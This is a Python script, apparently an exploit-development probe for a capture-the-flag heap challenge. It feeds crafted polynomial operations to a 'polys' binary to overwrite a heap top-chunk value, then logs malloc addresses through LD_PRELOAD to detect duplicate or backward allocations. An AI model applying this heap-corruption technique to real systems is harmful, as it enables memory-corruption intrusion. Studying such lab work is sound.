#!/usr/bin/env python3
import re
import subprocess
from pathlib import Path

MOD = 0x88000001
OLD_TOP = 0x1fcf1
ROOT = Path("/work")
ATT = ROOT / "solve/attempt-codex-01"
BIN = ATT / "extracted/polys"
PRELOAD = ATT / "malloc_min.so"

def inv(x): return pow(x, -1, MOD)

def make_input(target):
    c = (target * inv(OLD_TOP)) % MOD
    out = []
    def add_poly(idx, deg, coeff):
        out.extend(["1", str(idx), str(deg)])
        for i in range(deg + 1):
            out.append(str(coeff if i == 0 else 0))
    def mul(a, b):
        out.extend(["2", str(a), str(b)])
    add_poly(0, 15, 1)
    add_poly(2, 16, 1)
    for _ in range(14):
        mul(2, 0)
    add_poly(1, 0, c)
    for idx in [3, 4, 5, 6]:
        add_poly(idx, 0, 1)
    mul(0, 253)
    mul(1, 253)
    for idx in range(7, 30):
        add_poly(idx, 0, 1)
    out.append("5")
    return "\n".join(out) + "\n"

for k in range(0, 16):
    target = 0xcf1 + k * 0x1000
    data = make_input(target).encode()
    p = subprocess.run(
        [str(BIN)],
        input=data,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.PIPE,
        env={"LD_PRELOAD": str(PRELOAD)},
        timeout=3,
    )
    addrs = [int(x, 16) for x in re.findall(rb"malloc\(512\)=0x([0-9a-f]+)", p.stderr)]
    duplicate = len(addrs) != len(set(addrs))
    backwards = any(b <= a for a, b in zip(addrs, addrs[1:]))
    jumps = [b - a for a, b in zip(addrs, addrs[1:]) if b - a != 0x210]
    print(
        f"target={target:#x} rc={p.returncode} count={len(addrs)} "
        f"dup={duplicate} backwards={backwards} jumps={[hex(j) for j in jumps[:4]]}"
    )
